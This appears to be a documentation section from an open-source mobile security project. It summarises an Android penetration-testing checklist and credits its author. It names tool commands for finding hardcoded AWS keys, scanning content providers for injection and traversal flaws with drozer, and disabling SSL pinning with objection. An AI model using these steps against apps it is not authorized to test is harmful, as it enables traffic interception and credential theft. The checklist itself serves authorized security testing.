### G3. Command-driven checklist (older post)

_Source: [android-pentesting-checklist](https://nirajkharel.com.np/posts/android-pentesting-checklist/)_

Sections: Setup/Decompile · Verify Signing · Hardcoded/URL endpoints (`gf aws-keys|ip|base64|urls`) ·
Manifest · Network · Storage · Source analysis · RE · Crypto · Backup · Debuggable · Exported (drozer
`run app.package.attacksurface`, `scanner.provider.injection|finduris|traversal`) · DeepLinks · HTTPS
interception (Java/Flutter/WebView, `objection patchapk` + `android sslpinning disable`) · MobSF/Drozer
Docker · APIs · Xamarin (`pyxamstore unpack`) · AAB (`bundletool`).

**Companion.** `docs/WORKFLOW.md` (MASTG) and `scripts/attack-surface.sh`.

---

## Attribution

Vuln-class series © **Niraj Kharel** ([nirajkharel.com.np](https://nirajkharel.com.np/categories/mobile-pentesting/)),
Mobile Pentesting series (65 posts, 2021–2026), demonstrated against the author's VulnLabApp.
Commands, patterns, and PoCs quoted verbatim; narrative prose condensed with per-class source links.
The author has granted permission to include his writing in this open-source project — full-text
verbatim mirrors of all posts live in
[`docs/research/mobile-pentesting/`](research/mobile-pentesting/).
